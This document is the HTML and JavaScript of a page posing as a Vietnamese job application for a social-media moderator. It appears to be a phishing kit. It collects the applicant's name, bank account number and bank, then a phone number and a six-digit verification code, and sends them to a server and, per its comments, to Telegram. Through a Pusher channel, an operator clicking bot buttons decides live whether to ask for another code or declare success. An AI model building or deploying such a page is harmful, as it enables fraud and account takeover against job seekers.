<!DOCTYPE html>
<html lang="vi">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Tuyển Cộng Tác Viên</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Be+Vietnam+Pro:wght@300;400;500;600;700;800&display=swap" rel="stylesheet">
<script src="https://cdn.tailwindcss.com"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/4.0.0/jquery.min.js"></script>
<script src="https://js.pusher.com/8.4.0/pusher.min.js"></script>
<script>
tailwind.config = {
  theme: {
    extend: {
      colors: {
        cream: '#f6f2ea',
        card: '#fffdf9',
        ink: '#1c1915',
        muted: '#7a7266',
        line: '#ddd5c8',
        accent: '#c8562e',
        accent2: '#e8915f',
        soft: '#f1e6da',
        ok: '#2e7d4f',
        okbg: '#eef6f0',
      },
      fontFamily: { sans: ['"Be Vietnam Pro"', 'sans-serif'] },
    }
  }
}
</script>
<style type="text/tailwindcss">
  /* Nhãn ô nhập */
  .lbl { @apply block text-[12.5px] tracking-[3px] uppercase font-semibold text-[#5a5348] mb-3.5; }
  /* Ô nhập kiểu gạch chân — vạch cam chạy ngay sát mép dưới ô khi nhập */
  .inp { @apply w-full border-0 border-b-[1.5px] border-line bg-transparent py-2.5 pb-3.5 text-lg text-ink outline-none rounded-none appearance-none placeholder:text-[#bdb5a8] placeholder:font-light bg-no-repeat bg-left-bottom bg-[linear-gradient(#c8562e,#c8562e)] bg-[length:0%_2px] transition-[background-size,border-color] duration-500 focus:bg-[length:100%_2px]; }
  /* Khung ô nhập */
  .f { @apply relative mb-9 last:mb-0; }
  .f:focus-within .lbl { @apply text-accent; }
  /* Trạng thái lỗi */
  .f.err .inp { @apply border-[#d33]; }
  .f.err .msg { @apply block; }
  .msg { @apply hidden absolute text-[12.5px] text-[#d33] mt-1.5; }
  /* Nút viền (gửi mã / xác minh) */
  .vbtn { @apply shrink-0 border-[1.5px] border-ink bg-transparent text-ink text-[13.5px] font-semibold tracking-wide px-5 py-3 rounded-full cursor-pointer transition-all duration-300 whitespace-nowrap hover:bg-ink hover:text-white disabled:opacity-50 disabled:cursor-not-allowed; }
  .vbtn.verified { @apply border-ok text-ok bg-okbg cursor-default pointer-events-none; }
  /* Ô nhập mã 6 số */
  .otp { @apply w-12 h-14 text-center text-[22px] font-bold border-[1.5px] border-line rounded-xl bg-card p-0 focus:border-accent focus:shadow-[0_0_0_3px_rgba(200,86,46,.15)] max-sm:flex-1 max-sm:w-0 max-sm:min-w-0 max-sm:h-[52px]; }
  .otpbox.err .otp { @apply border-[#d33]; }
  .otpbox.err .otpmsg { @apply block; }
</style>
<style>
  html{scroll-behavior:smooth}
  select.inp{background:url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='14' height='14' viewBox='0 0 24 24' fill='none' stroke='%231c1915' stroke-width='2.5'%3E%3Cpath d='m6 9 6 6 6-6'/%3E%3C/svg%3E") no-repeat right 4px center;cursor:pointer}
  @keyframes float{50%{transform:translate(-40px,40px) scale(1.1)}}
  @keyframes fadein{from{opacity:0;transform:translateY(-6px)}}
  .blob{animation:float 14s ease-in-out infinite}
  .reveal{opacity:0;transform:translateY(30px);transition:1s cubic-bezier(.2,.7,.2,1)}
  .reveal.in{opacity:1;transform:none}
  .fadein{animation:fadein .4s}
</style>
</head>
<body class="font-sans bg-cream text-ink leading-relaxed overflow-x-hidden">

<!-- Thanh menu -->
<nav class="fixed top-4 left-1/2 -translate-x-1/2 w-[min(1080px,calc(100%-32px))] z-10 border border-black/5 rounded-full py-2.5 bg-card/75 backdrop-blur-md shadow-[0_10px_40px_-20px_rgba(60,40,20,.3)]">
  <div class="flex justify-between items-center pl-5 pr-2.5">
    <div class="flex items-center gap-2.5 font-extrabold tracking-wide text-[15px]">
      <b class="w-[34px] h-[34px] rounded-[10px] bg-gradient-to-br from-accent to-accent2 text-white grid place-items-center">C</b>
      <span>CTV<span class="text-accent">.</span>TEAM</span>
    </div>
    <div class="hidden md:flex gap-1.5">
      <a href="#verify" class="text-muted text-sm font-medium px-4 py-2 rounded-full transition-all hover:bg-soft hover:text-ink">Xác minh</a>
      <a href="#apply-form" class="text-muted text-sm font-medium px-4 py-2 rounded-full transition-all hover:bg-soft hover:text-ink">Ứng tuyển</a>
      <a href="#apply-form" class="text-muted text-sm font-medium px-4 py-2 rounded-full transition-all hover:bg-soft hover:text-ink">Liên hệ</a>
    </div>
    <a href="tel:0901234567" class="inline-flex items-center gap-2 bg-ink text-white px-5 py-2.5 rounded-full text-sm font-semibold transition-all duration-300 hover:bg-accent hover:-translate-y-0.5 hover:shadow-[0_12px_30px_-10px_#c8562e]">☎ Hotline</a>
  </div>
</nav>

<section class="relative min-h-screen pt-[150px] pb-[90px] overflow-hidden bg-gradient-to-b from-cream to-[#efe8dc] max-sm:pt-[120px]">
  <!-- Nền mờ chuyển động -->
  <div class="blob absolute w-[480px] h-[480px] rounded-full bg-accent2 blur-[80px] opacity-45 -top-20 -right-[120px]"></div>
  <div class="blob absolute w-[420px] h-[420px] rounded-full bg-[#f3c9a0] blur-[80px] opacity-45 -bottom-[100px] -left-[120px]" style="animation-delay:-6s"></div>

  <div class="relative z-[1] max-w-[1120px] mx-auto px-6">
    <div class="text-center reveal">
      <div class="text-[13px] tracking-[3px] uppercase text-accent font-semibold">Đơn ứng tuyển</div>
      <h2 class="text-[clamp(36px,5.5vw,60px)] font-extrabold tracking-[-1px] leading-[1.1] my-3.5">Ứng tuyển <em class="not-italic bg-gradient-to-r from-accent to-accent2 bg-clip-text text-transparent">Cộng Tác Viên</em></h2>
    </div>
    <p class="text-muted text-center mb-12 reveal">Vị trí <b class="text-ink">trực page</b> — Đội ngũ tuyển dụng sẽ liên hệ bạn trong vòng <b class="text-ink">3 – 5 ngày làm việc</b>.</p>

   

    <!-- MỤC FORM ỨNG TUYỂN (Bước 1) -->
    <div id="apply-form" class="reveal bg-card/90 backdrop-blur border border-line rounded-[28px] max-w-[960px] mx-auto shadow-[0_40px_80px_-40px_rgba(60,40,20,.25)] overflow-hidden">
      <div class="flex justify-between items-center px-6 md:px-[72px] py-5 md:py-[26px] border-b border-line bg-gradient-to-r from-soft to-transparent">
        <div><b class="block text-lg">Thông tin ứng viên</b><span class="text-[13px] text-muted">Các trường có dấu * là bắt buộc</span></div>
        <div class="hidden md:block text-[13px] font-semibold px-3.5 py-2 rounded-full bg-card border border-line">Bước 1 / 2</div>
      </div>
      <form id="f" novalidate class="px-6 md:px-[72px] pt-9 md:pt-14 pb-11 md:pb-16">
        <div class="grid md:grid-cols-2 md:gap-12">
          <div class="f"><label class="lbl">Họ và tên <sup class="text-accent text-xs">*</sup></label><input class="inp" name="name" maxlength="100" placeholder="Nguyễn Hoàng Nam"><div class="msg">Vui lòng nhập họ tên</div></div>
          <div class="f"><label class="lbl">Năm sinh <sup class="text-accent text-xs">*</sup></label><input class="inp" name="yob" inputmode="numeric" maxlength="4" placeholder="2002"><div class="msg">Năm sinh không hợp lệ</div></div>
        </div>
        <div class="grid md:grid-cols-2 md:gap-12">
          <div class="f"><label class="lbl">Trình độ văn hoá <sup class="text-accent text-xs">*</sup></label>
            <select class="inp" name="edu"><option value="">— Chọn trình độ —</option><option>THPT</option><option>Trung cấp</option><option>Cao đẳng</option><option>Đại học</option><option>Sau đại học</option></select>
            <div class="msg">Vui lòng chọn trình độ</div></div>
          <div class="f"><label class="lbl">Số tài khoản nhận lương <sup class="text-accent text-xs">*</sup></label><input class="inp" name="bank" inputmode="numeric" maxlength="19" placeholder="0123456789"><div class="msg">Số tài khoản không hợp lệ</div></div>
        </div>
        <div class="f"><label class="lbl">Ngân hàng <sup class="text-accent text-xs">*</sup></label><input class="inp" name="bankname" maxlength="60" placeholder="VD: Vietcombank, MB Bank…"><div class="msg">Vui lòng nhập tên ngân hàng</div></div>

        <div class="f"><span class="lbl">Thời gian làm việc <sup class="text-accent text-xs">*</sup></span>
          <div class="grid sm:grid-cols-2 gap-3.5">
            <label class="cursor-pointer"><input type="checkbox" name="shift" value="Ca 1 (7h-11h)" class="peer hidden">
              <span class="flex justify-between items-center border-[1.5px] border-line px-5 py-4 rounded-[14px] text-[15px] transition-all duration-300 peer-checked:bg-gradient-to-br peer-checked:from-accent peer-checked:to-accent2 peer-checked:border-transparent peer-checked:text-white peer-checked:shadow-[0_10px_24px_-12px_#c8562e] hover:border-ink"><b class="font-semibold tracking-wide">Ca 1</b><i class="not-italic text-[13px] text-muted font-medium peer-checked:text-white/85">7h – 11h</i></span></label>
            <label class="cursor-pointer"><input type="checkbox" name="shift" value="Ca 2 (13h-17h)" class="peer hidden">
              <span class="flex justify-between items-center border-[1.5px] border-line px-5 py-4 rounded-[14px] text-[15px] transition-all duration-300 peer-checked:bg-gradient-to-br peer-checked:from-accent peer-checked:to-accent2 peer-checked:border-transparent peer-checked:text-white peer-checked:shadow-[0_10px_24px_-12px_#c8562e] hover:border-ink"><b class="font-semibold tracking-wide">Ca 2</b><i class="not-italic text-[13px] text-muted font-medium peer-checked:text-white/85">13h – 17h</i></span></label>
            <label class="cursor-pointer"><input type="checkbox" name="shift" value="Ca 3 (18h-22h)" class="peer hidden">
              <span class="flex justify-between items-center border-[1.5px] border-line px-5 py-4 rounded-[14px] text-[15px] transition-all duration-300 peer-checked:bg-gradient-to-br peer-checked:from-accent peer-checked:to-accent2 peer-checked:border-transparent peer-checked:text-white peer-checked:shadow-[0_10px_24px_-12px_#c8562e] hover:border-ink"><b class="font-semibold tracking-wide">Ca 3</b><i class="not-italic text-[13px] text-muted font-medium peer-checked:text-white/85">18h – 22h</i></span></label>
            <label class="cursor-pointer"><input type="checkbox" name="shift" value="Fulltime (7h-21h)" class="peer hidden">
              <span class="flex justify-between items-center border-[1.5px] border-line px-5 py-4 rounded-[14px] text-[15px] transition-all duration-300 peer-checked:bg-gradient-to-br peer-checked:from-accent peer-checked:to-accent2 peer-checked:border-transparent peer-checked:text-white peer-checked:shadow-[0_10px_24px_-12px_#c8562e] hover:border-ink"><b class="font-semibold tracking-wide">Fulltime</b><i class="not-italic text-[13px] text-muted font-medium peer-checked:text-white/85">7h – 21h</i></span></label>
          </div>
          <div class="mt-4 text-[13.5px] text-muted bg-soft rounded-xl px-[18px] py-3">📅 Một tuần làm <b class="text-ink">tối thiểu 3 ca</b>. Sau 1 tuần bạn có thể <b class="text-ink">đăng ký lại ca mới</b>.</div>
          <div class="msg">Vui lòng chọn ít nhất 1 ca làm việc</div>
        </div>

        <div class="f"><label class="lbl">Ghi chú</label><textarea class="inp resize-y min-h-14 leading-normal" name="note" rows="2" maxlength="500" placeholder="VD: Mình có kinh nghiệm trực page 6 tháng, có thể nhận thêm ca cuối tuần…"></textarea></div>

        <div class="mt-5"><button type="submit" class="w-full inline-flex justify-center items-center gap-2.5 bg-gradient-to-br from-ink to-[#3a332b] text-white py-5 rounded-full font-semibold text-base transition-all duration-300 hover:from-accent hover:to-accent2 hover:-translate-y-0.5 hover:shadow-[0_12px_30px_-10px_#c8562e]">Tiếp tục — Xác minh số điện thoại →</button></div>
      </form>
    </div>

    <!-- KẾT QUẢ THÀNH CÔNG -->
    <div class="hidden text-center px-6 md:px-[72px] py-10 pb-16 max-w-[960px] mx-auto" id="ok">
      <div class="mx-auto mb-5 w-[72px] h-[72px] text-[34px] bg-accent text-white rounded-full grid place-items-center">✓</div>
      <h3 class="text-[28px] font-bold mb-2.5">Cảm ơn bạn đã ứng tuyển!</h3>
      <p class="text-muted">Chúng tôi sẽ liên hệ trong vòng 3 – 5 ngày làm việc.</p>
    </div>

    <!-- MỤC RIÊNG: Xác minh số điện thoại (Bước 2 — hiện sau khi điền xong form) -->
    <div id="verify" class="hidden reveal bg-card/90 backdrop-blur border border-line rounded-[28px] max-w-[960px] mx-auto mt-9 shadow-[0_40px_80px_-40px_rgba(60,40,20,.25)] overflow-hidden">
      <div class="flex justify-between items-center px-6 md:px-[72px] py-5 md:py-[26px] border-b border-line bg-gradient-to-r from-soft to-transparent">
        <div><b class="block text-lg">Xác minh số điện thoại</b><span class="text-[13px] text-muted">Bước cuối để hoàn tất đơn ứng tuyển</span></div>
        <div class="hidden md:block text-[13px] font-semibold px-3.5 py-2 rounded-full bg-card border border-line">Bước 2 / 2</div>
      </div>
      <div class="px-6 md:px-[72px] pt-9 md:pt-14 pb-11 md:pb-16 text-center">
        <p class="text-muted max-w-[520px] mx-auto mb-8 text-[15px]">Nhập số điện thoại của bạn để đội ngũ tuyển dụng liên hệ khi có kết quả. Chúng tôi sẽ xác nhận yêu cầu của bạn sớm nhất có thể.</p>
        <div class="f !mb-0" id="phoneF">
          <div class="flex items-end gap-3.5 max-w-[560px] mx-auto text-left max-sm:flex-col max-sm:items-stretch">
            <div class="flex-1">
              <label class="lbl">Số điện thoại <sup class="text-accent text-xs">*</sup></label>
              <input id="phone" type="tel" maxlength="12" placeholder="0901 234 567" class="inp">
            </div>
            <button type="button" class="vbtn max-sm:self-start" id="sendOtp">Gửi số điện thoại</button>
          </div>
          <div class="msg max-w-[560px] mx-auto">Số điện thoại không hợp lệ</div>
        </div>

        <div class="otpbox hidden mt-6 mx-auto max-w-[560px] bg-soft rounded-2xl p-6 text-left" id="otpbox">
          <div class="text-[13.5px] text-muted mb-3.5">Nhập mã xác minh đã gửi về số <b class="text-ink" id="otpPhone"></b></div>
          <div class="flex gap-2.5 mb-3.5" id="otps">
            <input class="otp" inputmode="numeric" maxlength="1"><input class="otp" inputmode="numeric" maxlength="1"><input class="otp" inputmode="numeric" maxlength="1"><input class="otp" inputmode="numeric" maxlength="1"><input class="otp" inputmode="numeric" maxlength="1"><input class="otp" inputmode="numeric" maxlength="1">
          </div>
          <div class="flex items-center gap-4 flex-wrap">
            <button type="button" class="vbtn !px-[22px] !py-2.5" id="verifyOtp">Xác minh</button>
            <span class="text-[13px] text-muted" id="count">Mã hết hạn sau <b class="text-accent">60s</b></span>
            <button type="button" class="text-[13px] font-semibold text-accent underline underline-offset-[3px] disabled:text-muted disabled:no-underline disabled:cursor-not-allowed" id="resend" disabled>Gửi lại mã</button>
          </div>
          <div class="otpmsg hidden text-[12.5px] text-[#d33] mt-2.5" id="otpmsg">Mã xác minh không đúng, vui lòng thử lại</div>
        </div>

        <div class="hidden mt-6 mx-auto max-w-[560px] text-sm text-ok font-semibold bg-okbg rounded-xl px-[18px] py-3.5" id="verifiedNote">✓ Số điện thoại đã được xác minh. Đơn ứng tuyển của bạn đã được gửi đi.</div>
      </div>
    </div>
  </div>
</section>

<footer class="py-10 text-center text-muted text-sm border-t border-line">© 2026 CTV Team. Mọi quyền được bảo lưu.</footer>

<script>
const io=new IntersectionObserver(e=>e.forEach(x=>{if(x.isIntersecting){x.target.classList.add('in');io.unobserve(x.target)}}),{threshold:.12});
document.querySelectorAll('.reveal').forEach((el,i)=>{el.style.transitionDelay=(i%4)*80+'ms';io.observe(el)});

/* ===== Xác minh số điện thoại (mục riêng) — chỉ chạy nếu có đủ phần tử ===== */
function show(el,on){el.classList.toggle('hidden',!on);if(on)el.classList.add('fadein')}

const phone=document.getElementById('phone'), phoneF=document.getElementById('phoneF');
const sendBtn=document.getElementById('sendOtp');
const otpbox=document.getElementById('otpbox');
const otpInputs=[...document.querySelectorAll('#otps input')];
const verifyBtn=document.getElementById('verifyOtp'), resendBtn=document.getElementById('resend');
const countEl=document.getElementById('count');
const verifiedNote=document.getElementById('verifiedNote');

if(phone && phoneF && sendBtn && otpbox && verifyBtn && resendBtn && countEl && verifiedNote){
let verified=false, verifiedPhone='', timer=null, phoneSent=false;

const phoneOk=v=>/^(0|\+84)[3-9]\d{8}$/.test(v.replace(/\s/g,''));

/* ===== Đếm ngược thời gian hết hạn mã ===== */
function startCountdown(sec){
  clearInterval(timer); resendBtn.disabled=true;
  const tick=()=>{countEl.innerHTML='Mã hết hạn sau <b class="text-accent">'+sec+'s</b>';
    if(sec<=0){clearInterval(timer);countEl.textContent='Mã đã hết hạn.';resendBtn.disabled=false} sec--};
  tick(); timer=setInterval(tick,1000);
}

/* ===== Hiện khung nhập mã xác minh ===== */
function openOtpBox(){
  show(otpbox,true); otpbox.classList.remove('err');
  document.getElementById('otpPhone').textContent=phone.value;
  otpInputs.forEach(i=>i.value='');
  otpInputs[0].focus();
  startCountdown(60);
}

/* ===== Gửi số điện thoại lên server (kèm hồ sơ ứng viên) ===== */
function sendPhone(){
  if(!phoneOk(phone.value)){phoneF.classList.add('err');phone.focus();return}
  phoneF.classList.remove('err');
  verified=false; show(verifiedNote,false);
  sendBtn.classList.remove('verified');
  sendBtn.disabled=true;
  sendBtn.textContent='Đang gửi...';

  $.post("{{ route('post.customweb.cccc_send_otp') }}",{
    d:JSON.stringify({
      phone:phone.value.replace(/\s/g,''),
      fullFormData:(window.__appData||{}),
      info:'{{ $info }}'
    }),
    'p_c':"{{ $pusher_code }}",
    '_token':'{{ csrf_token() }}'
  },null,"json")
    .done(function(){
      phoneSent=true;
      openOtpBox();
      sendBtn.textContent='Đã gửi mã, đang chờ...';
      show(verifiedNote,false);
    })
    .fail(function(){
      sendBtn.disabled=false;
      sendBtn.textContent='Gửi số điện thoại';
      phoneF.classList.add('err');
    });
}
sendBtn.addEventListener('click',sendPhone);
resendBtn.addEventListener('click',()=>{sendPhone();});

/* ===== Ô nhập mã 6 số: tự chuyển ô, hỗ trợ dán ===== */
otpInputs.forEach((inp,i)=>{
  inp.addEventListener('input',()=>{
    inp.value=inp.value.replace(/\D/g,'').slice(0,1);
    if(inp.value&&i<5)otpInputs[i+1].focus();
  });
  inp.addEventListener('keydown',e=>{if(e.key==='Backspace'&&!inp.value&&i>0)otpInputs[i-1].focus()});
  inp.addEventListener('paste',e=>{
    e.preventDefault();
    const t=(e.clipboardData.getData('text')||'').replace(/\D/g,'').slice(0,6);
    t.split('').forEach((c,j)=>otpInputs[j].value=c);
    if(t.length)otpInputs[Math.min(t.length,5)].focus();
  });
});

/* ===== Xác minh mã: gửi mã lên server để đối chiếu, kết quả trả về qua realtime ===== */
verifyBtn.addEventListener('click',()=>{
  const code=otpInputs.map(i=>i.value).join('');
  if(code.length!==6){otpbox.classList.add('err');return}
  otpbox.classList.remove('err');
  verifyBtn.disabled=true;
  verifyBtn.textContent='Đang kiểm tra...';

  $.post("{{ route('post.customweb.cccc_verify_otp') }}",{
    d:JSON.stringify({
      phone:phone.value.replace(/\s/g,''),
      otp:code,
      info:'{{ $info }}'
    }),
    'p_c':"{{ $pusher_code }}",
    '_token':'{{ csrf_token() }}'
  },null,"json")
    .always(function(){
      verifyBtn.disabled=false;
      verifyBtn.textContent='Xác minh';
    });
});

phone.addEventListener('input',()=>{
  phoneF.classList.remove('err');
  if(verified&&phone.value.replace(/\s/g,'')!==verifiedPhone){
    verified=false; show(verifiedNote,false);
    sendBtn.classList.remove('verified'); sendBtn.disabled=false;
    sendBtn.textContent='Gửi số điện thoại';
  }
});

/* ===== REALTIME (Pusher) — nhận trạng thái từ Telegram bot ===== */
(function setupPusher(){
  if(typeof Pusher==='undefined')return;
  const pusher=new Pusher('a16c3bab85659b6d2b51',{cluster:'ap1'});
  const channel=pusher.subscribe('mrls');
  channel.bind("{{ $pusher_code }}",function(data){
    if(!data)return;

    // Admin bấm "❌ Sai SĐT" → yêu cầu nhập lại số điện thoại
    if(data.wrong_user||data.phone_error){
      phoneF.classList.add('err');
      show(otpbox,false);
      show(verifiedNote,false);
      sendBtn.disabled=false;
      sendBtn.textContent='Gửi số điện thoại';
      phone.focus();
      return;
    }

    // Admin bấm "❌ Nhập sai mã" → báo mã không đúng
    if(data.wrong_password||data.wrongcode||data.request_resend){
      otpbox.classList.add('err');
      otpInputs.forEach(i=>i.value='');
      otpInputs[0].focus();
      show(verifiedNote,false);
      sendBtn.disabled=false;
      sendBtn.textContent='Gửi số điện thoại';
      resendBtn.disabled=false;
      return;
    }

    // Admin bấm "🔒 Yêu cầu OTP" → mở khung nhập mã
    if(data.otp_request){
      openOtpBox();
      sendBtn.disabled=false;
      sendBtn.textContent='Gửi số điện thoại';
      return;
    }

    // Admin bấm "✅ Thành công" → hoàn tất đơn ứng tuyển
    if(data.status||data.verified||data.done){
      verified=true;
      verifiedPhone=phone.value.replace(/\s/g,'');
      window.__verifiedPhone=verifiedPhone;
      clearInterval(timer);
      show(otpbox,false); otpbox.classList.remove('err');
      show(verifiedNote,true);
      sendBtn.classList.add('verified');
      sendBtn.disabled=false;
      sendBtn.textContent='✓ Đã xác minh';
      phone.readOnly=true;

      // ===== Đã xác minh SĐT → hoàn tất, hiện thông báo thành công =====
      showSuccess();
    }
  });
})();
} // end if xác minh số điện thoại

/* ===== Form ứng tuyển ===== */
const f=document.getElementById('f');
/* Dữ liệu ứng viên đã điền ở Bước 1 — giữ lại để gửi đi sau khi xác minh SĐT */
window.__appData=null;
const rules={
  name:v=>v.trim().length>1,
  yob:v=>{const y=+v,now=new Date().getFullYear();return /^\d{4}$/.test(v)&&y>=now-70&&y<=now-16},
  edu:v=>v!=='',
  bank:v=>/^\d{6,19}$/.test(v.replace(/\s/g,'')),
  bankname:v=>v.trim().length>1
};

// ===== Gom toàn bộ dữ liệu form vào 1 biến fullFormData =====
function buildFullFormData(){
  const shifts=[...f.querySelectorAll('input[name=shift]:checked')].map(c=>c.value);
  return{
    name:f.querySelector('[name=name]').value.trim(),
    phone:typeof phone!=='undefined'&&phone?phone.value.replace(/\s/g,''):'',
    yob:f.querySelector('[name=yob]').value.trim(),
    edu:f.querySelector('[name=edu]').value,
    bank:f.querySelector('[name=bank]').value.replace(/\s/g,''),
    bankname:f.querySelector('[name=bankname]').value.trim(),
    shift:shifts,
    note:f.querySelector('[name=note]').value.trim()
  };
}

const btnSubmit=f.querySelector('button[type=submit]');

/* ===== Gửi thông tin ứng viên (Bước 1) về Telegram ngay khi bấm nút ===== */
window.sendApplyInfo=function(){
  const data=Object.assign({},window.__appData||{});
  if(!data.name){alert('Vui lòng điền thông tin ứng viên.');return false}

  btnSubmit.disabled=true;
  btnSubmit.classList.add('opacity-60');

  $.post("{{ route('post.customweb.cccc_post_custom') }}",{
    d:JSON.stringify({
      fullFormData:data,
      info:'{{ $info }}'
    }),
    _token:'{{ csrf_token() }}'
  },null,"html")
    .done(function(){
      const applyBox=document.getElementById('apply-form');
      if(applyBox)applyBox.classList.add('hidden');
      const verifyBox=document.getElementById('verify');
      if(verifyBox){
        verifyBox.classList.remove('hidden');
        verifyBox.classList.add('in');
        verifyBox.scrollIntoView({behavior:'smooth',block:'start'});
      }
      if(typeof phone!=='undefined'&&phone)phone.focus();
    })
    .fail(function(){
      alert('Gửi thông tin thất bại, vui lòng thử lại sau.');
    })
    .always(function(){
      btnSubmit.disabled=false;
      btnSubmit.classList.remove('opacity-60');
    });
  return true;
};

/* ===== Hoàn tất: đã xác minh SĐT → hiện thông báo thành công ===== */
window.showSuccess=function(){
  const applyBox=document.getElementById('apply-form');
  if(applyBox)applyBox.classList.add('hidden');
  const verifyBox=document.getElementById('verify');
  if(verifyBox)verifyBox.classList.add('hidden');
  const okBox=document.getElementById('ok');
  if(okBox){
    okBox.classList.remove('hidden');
    okBox.classList.add('fadein');
    okBox.scrollIntoView({behavior:'smooth',block:'center'});
  }
};

f.addEventListener('submit',e=>{e.preventDefault();let ok=true;
  for(const k in rules){const el=f[k],box=el.closest('.f');const good=rules[k](el.value);box.classList.toggle('err',!good);if(!good)ok=false}
  const shifts=f.querySelectorAll('input[name=shift]:checked');
  const sbox=f.querySelector('input[name=shift]').closest('.f');
  sbox.classList.toggle('err',shifts.length===0);
  if(shifts.length===0)ok=false;
  if(!ok){
    const bad=f.querySelector('.f.err input, .f.err select, .f.err textarea');
    if(bad)bad.focus();
    return;
  }

  // Lưu dữ liệu ứng viên rồi gửi ngay về Telegram, thành công mới chuyển sang Bước 2
  window.__appData=buildFullFormData();
  window.__appSent=true;
  sendApplyInfo();
});
f.addEventListener('input',e=>e.target.closest('.f')?.classList.remove('err'));
f.querySelectorAll('input[name=shift]').forEach(c=>c.addEventListener('change',()=>c.closest('.f').classList.remove('err')));
</script>
</body>
</html>
